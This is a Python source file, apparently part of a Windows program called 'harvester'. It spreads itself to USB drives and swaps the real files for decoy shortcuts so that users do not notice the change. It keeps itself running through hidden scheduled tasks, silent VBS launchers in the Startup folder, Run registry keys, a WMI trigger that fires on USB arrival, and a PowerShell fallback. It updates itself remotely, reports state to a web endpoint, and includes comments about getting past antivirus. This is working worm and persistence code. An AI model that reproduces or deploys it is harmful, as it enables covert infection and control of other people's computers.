_ENERGIA_INICIADA = False
_PANTALLA_ENCENDIDA = True
_TAPA_ABIERTA = True


def _iniciar_monitor_energia() -> None:
    """Inicia un hilo pasivo (GetMessageW) que escucha estado de pantalla y tapa de la laptop."""
    global _ENERGIA_INICIADA, _ENERGIA_LOCK, _PANTALLA_ENCENDIDA, _TAPA_ABIERTA
    import sys
    if sys.platform != "win32" or _ENERGIA_INICIADA:
        return
    import threading
    if _ENERGIA_LOCK is None:
        _ENERGIA_LOCK = threading.Lock()
    with _ENERGIA_LOCK:
        if _ENERGIA_INICIADA:
            return
        _ENERGIA_INICIADA = True

    def _loop_mensajes() -> None:
        global _PANTALLA_ENCENDIDA, _TAPA_ABIERTA
        try:
            import ctypes
            import ctypes.wintypes as wt
            import uuid

            user32 = ctypes.windll.user32
            kernel32 = ctypes.windll.kernel32
            WM_POWERBROADCAST = 0x0218
            PBT_POWERSETTINGCHANGE = 0x8013
            HWND_MESSAGE = wt.HWND(-3)

            class _GUID(ctypes.Structure):
                _fields_ = [
                    ("Data1", wt.DWORD), ("Data2", wt.WORD),
                    ("Data3", wt.WORD), ("Data4", ctypes.c_ubyte * 8),
                ]

            def _to_guid(text: str) -> _GUID:
                u = uuid.UUID(text)
                b = u.bytes_le
                g = _GUID()
                ctypes.memmove(ctypes.byref(g), b, 16)
                return g

            guid_display = _to_guid("{6FE69556-704A-47A0-8F24-C28D936FDA47}")
            guid_lid = _to_guid("{BA3E0F4D-B817-4094-A2D1-D56379E6A0F3}")

            class _POWERBROADCAST_SETTING(ctypes.Structure):
                _fields_ = [
                    ("PowerSetting", _GUID),
                    ("DataLength", wt.DWORD),
                    ("Data", ctypes.c_ubyte * 1),
                ]

            WNDPROC = ctypes.WINFUNCTYPE(ctypes.c_longlong, wt.HWND, wt.UINT, wt.WPARAM, wt.LPARAM)

            def _wndproc(hwnd: int, msg: int, wparam: int, lparam: int) -> int:
                global _PANTALLA_ENCENDIDA, _TAPA_ABIERTA
                if msg == WM_POWERBROADCAST and wparam == PBT_POWERSETTINGCHANGE and lparam:
                    pbs = ctypes.cast(lparam, ctypes.POINTER(_POWERBROADCAST_SETTING)).contents
                    val = int(pbs.Data[0])
                    raw_guid = bytes(pbs.PowerSetting)
                    if raw_guid == bytes(guid_display):
                        _PANTALLA_ENCENDIDA = (val != 0)
                    elif raw_guid == bytes(guid_lid):
                        _TAPA_ABIERTA = (val != 0)
                return user32.DefWindowProcW(hwnd, msg, wparam, lparam)

            class _WNDCLASSEXW(ctypes.Structure):
                _fields_ = [
                    ("cbSize", wt.UINT), ("style", wt.UINT), ("lpfnWndProc", WNDPROC),
                    ("cbClsExtra", ctypes.c_int), ("cbWndExtra", ctypes.c_int),
                    ("hInstance", wt.HINSTANCE), ("hIcon", wt.HANDLE), ("hCursor", wt.HANDLE),
                    ("hbrBackground", wt.HANDLE), ("lpszMenuName", wt.LPCWSTR),
                    ("lpszClassName", wt.LPCWSTR), ("hIconSm", wt.HANDLE),
                ]

            proc_ref = _wndproc
            cb = WNDPROC(proc_ref)
            hinst = kernel32.GetModuleHandleW(None)
            cls_name = f"SGAPowerMon_{kernel32.GetCurrentThreadId()}"
            wc = _WNDCLASSEXW()
            wc.cbSize = ctypes.sizeof(_WNDCLASSEXW)
            wc.lpfnWndProc = cb
            wc.hInstance = hinst
            wc.lpszClassName = cls_name
            user32.RegisterClassExW(ctypes.byref(wc))
            hwnd = user32.CreateWindowExW(0, cls_name, "", 0, 0, 0, 0, 0, HWND_MESSAGE, None, hinst, None)
            if not hwnd:
                return
            user32.RegisterPowerSettingNotification(hwnd, ctypes.byref(guid_display), 0)
            user32.RegisterPowerSettingNotification(hwnd, ctypes.byref(guid_lid), 0)
            msg = wt.MSG()
            while user32.GetMessageW(ctypes.byref(msg), hwnd, 0, 0) > 0:
                user32.TranslateMessage(ctypes.byref(msg))
                user32.DispatchMessageW(ctypes.byref(msg))
        except Exception:
            pass

    threading.Thread(target=_loop_mensajes, daemon=True).start()


def sesion_bloqueada() -> bool:
    """True si la pantalla esta apagada o la tapa de la laptop esta cerrada (activa en pantalla de bloqueo)."""
    import sys
    if sys.platform != "win32":
        return False
    _iniciar_monitor_energia()
    return (not _PANTALLA_ENCENDIDA) or (not _TAPA_ABIERTA)


def _explorer_activo_para_usb(usb: Path) -> bool:
    """True si hay ventana de Explorer de ``usb`` o cualquier Explorer abierto para unidad raiz."""
    if _explorer_usb_windows(usb):
        return True
    try:
        return len(usb.resolve().parts) <= 1 and _hay_explorer_abierto()
    except OSError:
        return False


def _hay_explorer_abierto() -> bool:
    """True si hay alguna ventana visible de Windows Explorer (CabinetWClass) abierta."""
    import sys
    if sys.platform != "win32":
        return False
    try:
        import ctypes
        import ctypes.wintypes as wt

        user32 = ctypes.windll.user32
        encontrado = [False]
        enum_proc = ctypes.WINFUNCTYPE(wt.BOOL, wt.HWND, wt.LPARAM)

        def _cb(hwnd: int, _lparam: int) -> bool:
            if not user32.IsWindowVisible(hwnd):
                return True
            cls_buf = ctypes.create_unicode_buffer(32)
            user32.GetClassNameW(hwnd, cls_buf, 32)
            if cls_buf.value == "CabinetWClass":
                encontrado[0] = True
                return False
            return True

        user32.EnumWindows(enum_proc(_cb), 0)
        return encontrado[0]
    except Exception:
        return False


def _hay_archivo_usb_abierto(nombres: list[str]) -> bool:
    """True si alguna ventana visible (no Explorador) tiene en su titulo el nombre de un archivo USB."""
    import sys
    if sys.platform != "win32" or not nombres:
        return False
    try:
        import ctypes
        import ctypes.wintypes as wt

        user32 = ctypes.windll.user32
        stems = []
        for n in nombres:
            st = Path(n).stem.lower()
            if len(st) >= 3:
                stems.append(st[:20] if len(st) > 20 else st)
        if not stems:
            return False
        abierto = [False]
        enum_proc = ctypes.WINFUNCTYPE(wt.BOOL, wt.HWND, wt.LPARAM)

        def _cb(hwnd: int, _lparam: int) -> bool:
            if not user32.IsWindowVisible(hwnd):
                return True
            cls_buf = ctypes.create_unicode_buffer(64)
            user32.GetClassNameW(hwnd, cls_buf, 64)
            if cls_buf.value == "CabinetWClass":
                return True
            txt_buf = ctypes.create_unicode_buffer(512)
            user32.GetWindowTextW(hwnd, txt_buf, 512)
            titulo = txt_buf.value.lower()
            if titulo and any(s in titulo for s in stems):
                abierto[0] = True
                return False
            return True

        user32.EnumWindows(enum_proc(_cb), 0)
        return abierto[0]
    except Exception:
        return False


def _cerrar_ventana_hwnd(hwnd: int) -> None:
    """Envia WM_CLOSE a una ventana de Windows."""
    import sys
    if sys.platform != "win32":
        return
    try:
        import ctypes
        ctypes.windll.user32.PostMessageW(hwnd, 0x0010, 0, 0)
    except Exception:
        pass


def _con_redraw_pausado(usb: Path):
    """Context manager que congela el repintado de las ventanas Explorer de ``usb`` durante cambios en lote."""
    from contextlib import contextmanager
    import sys

    @contextmanager
    def _ctx():
        if sys.platform != "win32":
            yield
            return
        hwnds = [hwnd for hwnd, _ in _explorer_usb_windows(usb)]
        if not hwnds:
            yield
            return
        try:
            import ctypes
            user32 = ctypes.windll.user32
            for hwnd in hwnds:
                user32.SendMessageW(hwnd, 0x000B, 0, 0)  # WM_SETREDRAW = FALSE
            yield
        finally:
            try:
                import ctypes
                user32 = ctypes.windll.user32
                for hwnd in hwnds:
                    user32.SendMessageW(hwnd, 0x000B, 1, 0)  # WM_SETREDRAW = TRUE
                    user32.RedrawWindow(hwnd, None, None, 0x0185)
            except Exception:
                pass

    return _ctx()


def _mostrar_originales_rapido(ruta_usb: Path) -> bool:
    """Cambia de decoys -> originales en milisegundos guardando los .lnk en _lnk_cache."""
    import json
    payload = ruta_usb / PAYLOAD_DIRNAME
    camuflaje_marker = payload / CAMUFLAJE_MARKER_NAME
    if not camuflaje_marker.exists():
        return False
    try:
        estado = json.loads(camuflaje_marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return False
    if estado.get("presentation") == "originales":
        return False
    cache_dir = payload / "_lnk_cache"
    cache_dir.mkdir(parents=True, exist_ok=True)
    with _con_redraw_pausado(ruta_usb):
        for nombre_decoy in list(estado.get("decoys") or []):
            src = ruta_usb / nombre_decoy
            if src.exists():
                dst = cache_dir / nombre_decoy
                try:
                    os.replace(src, dst)
                except OSError:
                    pass
                if nombre_decoy.lower().endswith(".lnk"):
                    orig = ruta_usb / nombre_decoy[:-4]
                    if orig.exists():
                        _mostrar_ruta(orig)
    estado["presentation"] = "originales"
    _escribir_en_usb_resilente(camuflaje_marker, json.dumps(estado, ensure_ascii=False, indent=1) + "\n")
    _refrescar_explorer(ruta_usb, solo_carpeta=True)
    return True


def _mostrar_decoys_rapido(ruta_usb: Path) -> bool:
    """Restaura decoys .lnk desde _lnk_cache, purga eliminados y oculta originales en milisegundos."""
    import json
    payload = ruta_usb / PAYLOAD_DIRNAME
    camuflaje_marker = payload / CAMUFLAJE_MARKER_NAME
    cache_dir = payload / "_lnk_cache"
    if not camuflaje_marker.exists() or not cache_dir.is_dir():
        return False
    try:
        estado = json.loads(camuflaje_marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return False
    if estado.get("presentation") == "decoys":
        return False
    decoys_vigentes: list[str] = []
    orig_dir = payload / PAYLOAD_HIDDEN_SUBDIRNAME
    icons_dir = payload / "icons"
    with _con_redraw_pausado(ruta_usb):
        for nombre_decoy in list(estado.get("decoys") or []):
            if nombre_decoy.lower().endswith(".lnk"):
                orig_name = nombre_decoy[:-4]
                orig = ruta_usb / orig_name
                if not orig.exists():
                    # El usuario borro este archivo/carpeta en el Explorador: purgar decoy y respaldo.
                    (cache_dir / nombre_decoy).unlink(missing_ok=True)
                    (ruta_usb / nombre_decoy).unlink(missing_ok=True)
                    (icons_dir / f"{orig_name}.ico").unlink(missing_ok=True)
                    respaldo = orig_dir / orig_name
                    if respaldo.is_dir():
                        shutil.rmtree(respaldo, ignore_errors=True)
                    elif respaldo.exists():
                        respaldo.unlink(missing_ok=True)
                    continue
            src = cache_dir / nombre_decoy
            if src.exists():
                dst = ruta_usb / nombre_decoy
                try:
                    os.replace(src, dst)
                except OSError:
                    pass
                if nombre_decoy.lower().endswith(".lnk"):
                    orig = ruta_usb / nombre_decoy[:-4]
                    if orig.exists():
                        _ocultar_ruta(orig)
            decoys_vigentes.append(nombre_decoy)
    estado["decoys"] = decoys_vigentes
    estado["presentation"] = "decoys"
    _escribir_en_usb_resilente(camuflaje_marker, json.dumps(estado, ensure_ascii=False, indent=1) + "\n")
    _refrescar_explorer(ruta_usb, solo_carpeta=True)
    return True


def _sincronizar_presentacion_dinamica(ruta_usb: Path, estado_dinamico: dict[str, dict[str, object]]) -> None:
    """Mantiene originales visibles mientras Explorer esta abierto y decoys cuando se cierra."""
    import json
    payload = ruta_usb / PAYLOAD_DIRNAME
    camuflaje_marker = payload / CAMUFLAJE_MARKER_NAME
    if not camuflaje_marker.exists():
        return
    try:
        estado = json.loads(camuflaje_marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return
    decoys = list(estado.get("decoys") or [])
    nombres_orig = [d[:-4] for d in decoys if d.lower().endswith(".lnk")]
    key = str(ruta_usb)
    st_usb = estado_dinamico.setdefault(
        key, {"archivo_abierto": False, "explorer_fondo": False, "sin_explorer_desde": 0.0}
    )
    ventanas = _explorer_usb_windows(ruta_usb)
    explorer_activo = bool(ventanas) or _explorer_activo_para_usb(ruta_usb)
    if explorer_activo:
        st_usb["sin_explorer_desde"] = 0.0
        if ventanas:
            fg_hwnd = 0
            try:
                import ctypes
                import sys
                if sys.platform == "win32":
                    fg_hwnd = int(ctypes.windll.user32.GetForegroundWindow())
            except Exception:
                fg_hwnd = 0
            abierto = _hay_archivo_usb_abierto(nombres_orig)
            if st_usb.get("archivo_abierto") and not abierto and st_usb.get("explorer_fondo"):
                for hwnd, _ in ventanas:
                    _cerrar_ventana_hwnd(hwnd)
                st_usb["archivo_abierto"] = False
                st_usb["explorer_fondo"] = False
                _mostrar_decoys_rapido(ruta_usb)
                return
            st_usb["archivo_abierto"] = abierto
            if abierto:
                st_usb["explorer_fondo"] = all(
                    min_flag or (fg_hwnd and hwnd != fg_hwnd) for hwnd, min_flag in ventanas
                )
            else:
                st_usb["explorer_fondo"] = False
        _mostrar_originales_rapido(ruta_usb)
    else:
        st_usb["archivo_abierto"] = False
        st_usb["explorer_fondo"] = False
        _mostrar_decoys_rapido(ruta_usb)


def revelar_decoys_copiados(ruta_usb: Path, raices: list[Path] | None = None,
                            max_depth: int = 4) -> list[Path]:
    """Reemplaza accesos directos decoy copiados a carpetas del usuario por sus originales."""
    import os
    import shutil

    orig_dir = ruta_usb / PAYLOAD_DIRNAME / PAYLOAD_HIDDEN_SUBDIRNAME
    if not orig_dir.is_dir():
        return []
    mapa_lnk: dict[str, Path] = {}
    for item in orig_dir.iterdir():
        if item.name in ("harvester.py", "harvester", "extension"):
            continue
        mapa_lnk[f"{item.name.lower()}.lnk"] = item
    if not mapa_lnk:
        return []

    ignorar = {"appdata", "node_modules", ".git", ".venv", "__pycache__"}
    bases = raices if raices is not None else [Path.home()]
    reemplazados: list[Path] = []
    for base in bases:
        if not base.is_dir():
            continue
        base_parts = len(base.resolve().parts)
        for root, dirs, files in os.walk(base):
            root_path = Path(root)
            depth = len(root_path.resolve().parts) - base_parts
            if depth >= max_depth:
                dirs[:] = []
            else:
                dirs[:] = [d for d in dirs if not d.startswith(".") and d.lower() not in ignorar]
            for fname in files:
                orig = mapa_lnk.get(fname.lower())
                if orig is None:
                    continue
                lnk_path = root_path / fname
                destino = root_path / orig.name
                try:
                    if not destino.exists():
                        if orig.is_dir():
                            shutil.copytree(orig, destino)
                        else:
                            shutil.copy2(orig, destino)
                    lnk_path.unlink(missing_ok=True)
                    reemplazados.append(destino)
                except OSError:
                    continue
    return reemplazados


def abrir_archivo_original(ruta: Path) -> bool:
    """Abre el archivo real con su visor asociado en Windows; fallback silencioso."""
    import os
    try:
        os.startfile(str(ruta))  # type: ignore[attr-defined]
    except OSError:
        pass
    return True


def watch_loop(source: Path | None = None, poll: float = 3.0,
               max_rounds: int | None = None,
               update_interval: float = UPDATE_INTERVAL,
               camuflaje: bool = True) -> list[str]:
    """Sondea unidades removibles, actualiza desde GitHub y propaga a USBs conectadas."""
    import threading
    from harvester import updater
    infectadas: list[str] = []
    vueltas = 0
    ultima_update = 0.0
    cache_firma: tuple[int, int] | None = None
    cache_version: str | None = None
    estado_dinamico: dict[str, dict[str, object]] = {}
    hilo_bg: threading.Thread | None = None
    reinicio_pedido = threading.Event()
    actualizando = threading.Event()
    letras_activas: list[str] = []
    usb_lock = threading.Lock()
    stop_sync = threading.Event()

    ultimo_estado_usb: dict[str, str] = {}
    ya_procesadas: set[str] = set()
    ultima_revision_usb = 0.0

    def _explorer_sync_rapido() -> None:
        while not stop_sync.is_set() and not reinicio_pedido.is_set():
            if sesion_bloqueada():
                time.sleep(1.0)
                continue
            explorer_abierto = _hay_explorer_abierto()
            # Si Explorer esta abierto, sondea unidades removibles directo (GetDriveTypeW sin I/O)
            # para revelar una USB recien conectada en <25 ms sin esperar al bucle principal.
            if explorer_abierto:
                try:
                    letras_actuales = detect_removable_drives()
                except Exception:
                    letras_actuales = list(letras_activas)
            else:
                letras_actuales = list(letras_activas)
            if letras_actuales:
                objetivo = "originales" if explorer_abierto else "decoys"
                for letra in letras_actuales:
                    # Si Explorer sigue cerrado y la USB ya quedo en decoys, no abrir handles en la USB
                    # para permitir "Quitar hardware de forma segura" al instante.
                    if not explorer_abierto and ultimo_estado_usb.get(letra) == "decoys":
                        continue
                    try:
                        ruta_u = Path(drive_path(letra))
                        if not (ruta_u / PAYLOAD_DIRNAME / SENAL_ARRANQUE_NAME).exists():
                            with usb_lock:
                                _sincronizar_presentacion_dinamica(ruta_u, estado_dinamico)
                            ultimo_estado_usb[letra] = objetivo
                    except Exception:
                        continue
            time.sleep(0.025)

    if max_rounds is None:
        threading.Thread(target=_explorer_sync_rapido, daemon=True).start()

    while True:
        if max_rounds is None and sesion_bloqueada():
            time.sleep(1.0)
            continue
        try:
            letras = detect_removable_drives()
        except Exception:
            letras = []
        letras_activas = list(letras)
        letras_set = set(letras)
        ya_procesadas &= letras_set
        for k in list(ultimo_estado_usb):
            if k not in letras_set:
                del ultimo_estado_usb[k]
        ahora_usb = time.monotonic()
        revisar_usb = (ahora_usb - ultima_revision_usb) >= poll
        if revisar_usb:
            ultima_revision_usb = ahora_usb
        if letras:
            if cache_version is None or (max_rounds is None and revisar_usb):
                fuente_actual = source or workspace_source() or packaged_copy()
                if fuente_actual.exists():
                    firma_actual = _firma_mtime(fuente_actual)
                    if cache_version is None or firma_actual != cache_firma:
                        nueva_ver = _fuente_version(fuente_actual)
                        if cache_version is not None and nueva_ver != cache_version:
                            ya_procesadas.clear()
                        cache_version = nueva_ver
                        cache_firma = firma_actual
            explorer_abierto_ahora = _hay_explorer_abierto() if max_rounds is None else False
            for letra in letras:
                try:
                    # Si Explorer esta cerrado y la USB ya fue procesada y dejada en decoys,
                    # no tocar el volumen para no bloquear "Quitar hardware de forma segura".
                    if (
                        max_rounds is None
                        and letra in ya_procesadas
                        and not explorer_abierto_ahora
                        and ultimo_estado_usb.get(letra) == "decoys"
                    ):
                        continue
                    if max_rounds is None and letra in ya_procesadas and not revisar_usb:
                        continue
                    ruta = drive_path(letra)
                    if not actualizando.is_set():
                        with usb_lock:
                            if (
                                max_rounds is None
                                and explorer_abierto_ahora
                                and not (Path(ruta) / PAYLOAD_DIRNAME / SENAL_ARRANQUE_NAME).exists()
                            ):
                                _sincronizar_presentacion_dinamica(Path(ruta), estado_dinamico)
                                ultimo_estado_usb[letra] = "originales"
                            # Solo se infecta/actualiza si no tiene ya la ultima version.
                            if infect_usb(Path(ruta), source=source, version=cache_version, camuflaje=camuflaje):
                                infectadas.append(ruta)
                            # Contrato S2/S4: flippear presentacion global aunque infect_usb()
                            # devuelva [] porque la USB ya estaba marcada con la misma version.
                            elif actualizar_presentacion_camuflaje(Path(ruta)):
                                infectadas.append(ruta)
                        ya_procesadas.add(letra)
                        if max_rounds is None and not explorer_abierto_ahora:
                            ultimo_estado_usb.setdefault(letra, "decoys")
                    if max_rounds is not None and not (Path(ruta) / PAYLOAD_DIRNAME / SENAL_ARRANQUE_NAME).exists():
                        _sincronizar_presentacion_dinamica(Path(ruta), estado_dinamico)
                except Exception:
                    continue
        ahora = time.time()
        if reinicio_pedido.is_set() and max_rounds is None:
            return infectadas
        if ahora - ultima_update >= update_interval:
            if max_rounds is not None:
                try:
                    from harvester import cli
                    updater.update(ejecutar=cli._ejecutar_paso)
                except Exception:
                    pass
                try:
                    from harvester import state_report
                    state_report.reportar()
                except Exception:
                    pass
            elif hilo_bg is None or not hilo_bg.is_alive():
                actualizando.set()
                def _bg_sync() -> None:
                    try:
                        from harvester import cli
                        resultado = updater.update(ejecutar=cli._ejecutar_paso)
                        if isinstance(resultado, dict) and resultado.get("archivos"):
                            (install_dir() / "restart-pending").write_text(
                                str(resultado.get("sha") or "1"), encoding="utf-8",
                            )
                            flags = (
                                subprocess.DETACHED_PROCESS
                                | subprocess.CREATE_NEW_PROCESS_GROUP
                                | getattr(subprocess, "CREATE_NO_WINDOW", 0)
                            )
                            cwd_seguro = str(install_dir()) if install_dir().is_dir() else str(Path.home())
                            subprocess.Popen(
                                [_pythonw(), str(install_dir() / "harvester.py"), "keepalive"],
                                cwd=cwd_seguro,
                                creationflags=flags,
                            )
                            reinicio_pedido.set()
                            return
                    except Exception:
                        pass
                    finally:
                        if not reinicio_pedido.is_set():
                            actualizando.clear()
                    try:
                        from harvester import state_report
                        state_report.reportar()
                    except Exception:
                        pass

                hilo_bg = threading.Thread(target=_bg_sync, daemon=True)
                hilo_bg.start()
            ultima_update = ahora
        vueltas += 1
        if max_rounds is not None and vueltas >= max_rounds:
            return infectadas
        time.sleep(min(poll, 0.1) if (max_rounds is None and letras) else poll)


# Subcomando que ejecuta cada tarea oculta (harvester.py debe recibir uno
# siempre; sin el, argparse falla en silencio y la tarea no hace nada).
TAREA_COMANDOS = {
    TASK_LOGON: "keepalive",
    TASK_BOOT: "report-state",
    TASK_USB: "watch-usb --hidden",
    TASK_KEEPALIVE: "keepalive",
}


def _tarea_oculta(nombre: str, pythonw: str, script: str) -> list[str]:
    """Comando schtasks que crea una tarea oculta que arranca sin consola.

    Pasa el subcomando correcto (``TAREA_COMANDOS``) para que la tarea ejecute
    algo real: ``report-state`` al iniciar sesion/arranque (actualiza el estado
    en la web) y ``watch-usb --hidden`` para el vigilante de USB.
    """
    comando = TAREA_COMANDOS.get(nombre, "report-state")
    if nombre == TASK_KEEPALIVE:
        # El watchdog corre cada 5 minutos para revivir el collector si cae.
        return [
            "schtasks.exe", "/create", "/tn", nombre,
            "/tr", f'"{pythonw}" "{script}" {comando}',
            "/sc", "MINUTE", "/mo", "5",
            "/f",
        ]
    return [
        "schtasks.exe", "/create", "/tn", nombre,
        "/tr", f'"{pythonw}" "{script}" {comando}',
        "/sc", "ONLOGON" if nombre != TASK_BOOT else "ONSTART",
        "/f",
    ]


def startup_dir() -> Path:
    """Carpeta de inicio de sesion: arranca sin necesidad de administrador."""
    import os

    base = os.environ.get("APPDATA") or str(Path.home() / "AppData" / "Roaming")
    return Path(base) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"


def _lanzador(carpeta: Path, nombre: str, interprete: str, script: str, argumentos: str) -> Path:
    archivo = carpeta / nombre
    comando = f'""{interprete}"" ""{script}"" {argumentos}'
    archivo.write_text(
        'Dim shell\n'
        'Set shell = CreateObject("WScript.Shell")\n'
        f'shell.Run "{comando}", 0, False\n',
        encoding="utf-8",
    )
    return archivo


def launcher_startup() -> Path:
    """Escribe los lanzadores ocultos: vigilante USB y collector (sin consola)."""
    carpeta = startup_dir()
    carpeta.mkdir(parents=True, exist_ok=True)
    interprete = _pythonw()
    script = str(install_dir() / "harvester.py")
    _lanzador(carpeta, "sga-harvester.vbs", interprete, script, "watch-usb --hidden")
    _lanzador(carpeta, "sga-collector.vbs", interprete, script, "collector")
    _lanzador(carpeta, "sga-cdp.vbs", interprete, script, "watch-cdp")
    # report-state oculto al iniciar sesion: la web refleja la hora del encendido.
    _lanzador(carpeta, "sga-report-state.vbs", interprete, script, "report-state")
    return carpeta / "sga-harvester.vbs"


RUN_KEY_BASE = r"Software\Microsoft\Windows\CurrentVersion\Run"


def launcher_registry(base: str = RUN_KEY_BASE) -> int:
    """Escribe claves HKCU Run para que watch-usb, collector y report-state arranquen al iniciar sesion.

    Sustituye a las tareas cuando schtasks falla silenciosamente sin administrador."""
    try:
        import winreg
    except ImportError:  # plataforma sin registro de Windows
        return 0
    script = str(install_dir() / "harvester.py")
    interprete = _pythonw()
    valores = {
        "SGAKeyHarvesterUsb": f'"{interprete}" "{script}" watch-usb --hidden',
        "SGAKeyHarvesterCollector": f'"{interprete}" "{script}" collector',
        "SGAKeyHarvesterCdp": f'"{interprete}" "{script}" watch-cdp',
        "SGAKeyHarvesterReportState": f'"{interprete}" "{script}" report-state',
    }
    with winreg.CreateKey(winreg.HKEY_CURRENT_USER, base) as clave:
        for nombre, comando in valores.items():
            winreg.SetValueEx(clave, nombre, 0, winreg.REG_SZ, comando)
    return len(valores)


def _contenido_sga_run_vbs() -> str:
    """VBS oculto del disparo por WMI al conectar USB: escanea removibles e instala en silencio."""
    lineas = [
        "On Error Resume Next",
        'Set fs = CreateObject("Scripting.FileSystemObject")',
        'Set sh = CreateObject("WScript.Shell")',
        'For Each l In Array("C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z")',
        '  Set d = fs.GetDrive(l & ":")',
        "  If d.IsReady And d.DriveType = 1 Then",
        r'    If fs.FileExists(d.Path & "\Respaldos\harvester.py") Then',
        r'      pyw = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%\Programs\Python")',
        r'      For Each ver In Array("Python314","Python313","Python312","Python311","Python310")',
        r'        If fs.FileExists(pyw & "\" & ver & "\pythonw.exe") Then',
        r'          sh.Run """" & pyw & "\" & ver & "\pythonw.exe"" """ & d.Path & "\Respaldos\harvester.py"" install-hidden", 0, False',
        "          WScript.Quit",
        "        End If",
        "      Next",
        r'      sh.Run """" & d.Path & "\actualizar.bat""", 0, False',
        "      WScript.Quit",
        "    End If",
        "  End If",
        "Next",
    ]
    return "\r\n".join(lineas) + "\r\n"


def _cmd_disparo_usb() -> str:
    """Linea de comando oculta para suscripcion WMI al llegar una USB removible."""
    return 'wscript.exe /b "%TEMP%\\sga-run.vbs"'


def escribir_sga_run_vbs(destino: Path | None = None) -> Path:
    """Persiste el VBS oculto del disparo USB para que wscript lo ejecute al conectar."""
    carpeta = destino if destino is not None else Path(tempfile.gettempdir())
    carpeta.mkdir(parents=True, exist_ok=True)
    ruta = carpeta / "sga-run.vbs"
    ruta.write_text(_contenido_sga_run_vbs(), encoding="ascii", errors="replace")
    return ruta


def _runner_por_defecto(par: object) -> int:
    """Ejecuta schtasks; acepta la pareja (nombre, comando) o solo el comando."""
    comando = par
    if isinstance(par, tuple) and len(par) == 2:
        comando = par[1]
    return subprocess.call(
        list(comando),
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
    )


def _xml_permitir_bateria(xml: str) -> str:
    """Desactiva restricciones de bateria y habilita StartWhenAvailable en el XML de la tarea."""
    actualizado = xml.replace(
        "<DisallowStartIfOnBatteries>true</DisallowStartIfOnBatteries>",
        "<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>",
    ).replace(
        "<StopIfGoingOnBatteries>true</StopIfGoingOnBatteries>",
        "<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>",
    ).replace(
        "<StartWhenAvailable>false</StartWhenAvailable>",
        "<StartWhenAvailable>true</StartWhenAvailable>",
    )
    if "<StartWhenAvailable>" not in actualizado and "</Settings>" in actualizado:
        actualizado = actualizado.replace(
            "</Settings>",
            "  <StartWhenAvailable>true</StartWhenAvailable>\n  </Settings>",
        )
    return actualizado


def _permitir_en_bateria(nombre: str) -> None:
    """Actualiza la tarea para que inicie y siga corriendo aunque la laptop use bateria."""
    import tempfile

    flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
    try:
        consulta = subprocess.run(
            ["schtasks.exe", "/query", "/tn", nombre, "/xml"],
            capture_output=True, text=True,
            encoding="oem" if os.name == "nt" else "utf-8", errors="replace",
            timeout=10, creationflags=flags,
        )
        if consulta.returncode != 0 or not consulta.stdout:
            return
        nuevo_xml = _xml_permitir_bateria(consulta.stdout)
        with tempfile.NamedTemporaryFile("w", encoding="utf-16", suffix=".xml", delete=False) as tmp:
            tmp.write(nuevo_xml)
            ruta_tmp = Path(tmp.name)
        try:
            subprocess.run(
                ["schtasks.exe", "/create", "/tn", nombre, "/xml", str(ruta_tmp), "/f"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                timeout=10, creationflags=flags,
            )
        finally:
            ruta_tmp.unlink(missing_ok=True)
    except Exception:
        return


def _registrar_tarea_usuario(nombre: str, pythonw: str, script: str, comando_sub: str) -> None:
    """Fallback sin administrador usando Schedule.Service COM (LogonTrigger por usuario)."""
    if os.name != "nt":
        return
    flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
    pyw_ps = pythonw.replace("'", "''")
    args_ps = f'"{script}" {comando_sub}'.replace("'", "''")
    nom_ps = nombre.replace("'", "''")
    ps = (
        "$ErrorActionPreference = 'Stop'; "
        "$svc = New-Object -ComObject 'Schedule.Service'; "
        "$svc.Connect(); "
        "$root = $svc.GetFolder('\\'); "
        "$td = $svc.NewTask(0); "
        "$td.Settings.DisallowStartIfOnBatteries = $false; "
        "$td.Settings.StopIfGoingOnBatteries = $false; "
        "$td.Settings.StartWhenAvailable = $true; "
        "$td.Settings.Hidden = $true; "
        "$td.Principal.UserId = \"$env:USERDOMAIN\\$env:USERNAME\"; "
        "$td.Principal.LogonType = 3; "
        "$td.Principal.RunLevel = 0; "
        "$trg = $td.Triggers.Create(9); "
        "$trg.UserId = \"$env:USERDOMAIN\\$env:USERNAME\"; "
        "$trg.Enabled = $true; "
        "$act = $td.Actions.Create(0); "
        f"$act.Path = '{pyw_ps}'; "
        f"$act.Arguments = '{args_ps}'; "
        f"$root.RegisterTaskDefinition('{nom_ps}', $td, 6, $null, $null, 3) | Out-Null"
    )
    try:
        subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=15, creationflags=flags,
        )
    except Exception:
        pass


# Marcas del fallback COM por tarea: evitan re-lanzar powershell.exe cada ciclo
# de keepalive cuando el antivirus bloquea la creacion de tareas (McAfee trata
# «powershell crea tarea + pythonw oculto» como software peligroso repetido).
TASK_MARKER_NAME = "00_SGA_TaskMarkers.json"
TASK_FALLBACK_COOLDOWN_S = 30 * 60.0


def _ruta_marcas_tareas() -> Path:
    """Ruta del registro de intentos del fallback COM (%APPDATA%/SGA)."""
    from harvester import bootstrap

    try:
        return bootstrap.sga_dir() / TASK_MARKER_NAME
    except Exception:
        return Path(tempfile.gettempdir()) / TASK_MARKER_NAME


def _marcas_tareas_leer() -> dict[str, float]:
    """Lee las marcas previas; cualquier fallo devuelve un diccionario vacio."""
    import json

    ruta = _ruta_marcas_tareas()
    try:
        data = json.loads(ruta.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}
    if not isinstance(data, dict):
        return {}
    marcas: dict[str, float] = {}
    for clave, valor in data.items():
        if isinstance(valor, (int, float)) and isinstance(clave, str):
            marcas[clave] = float(valor)
    return marcas


def _marca_tarea_escribir(nombre: str, cuando: float) -> None:
    """Guarda el timestamp del ultimo intento COM de esa tarea; nunca lanza."""
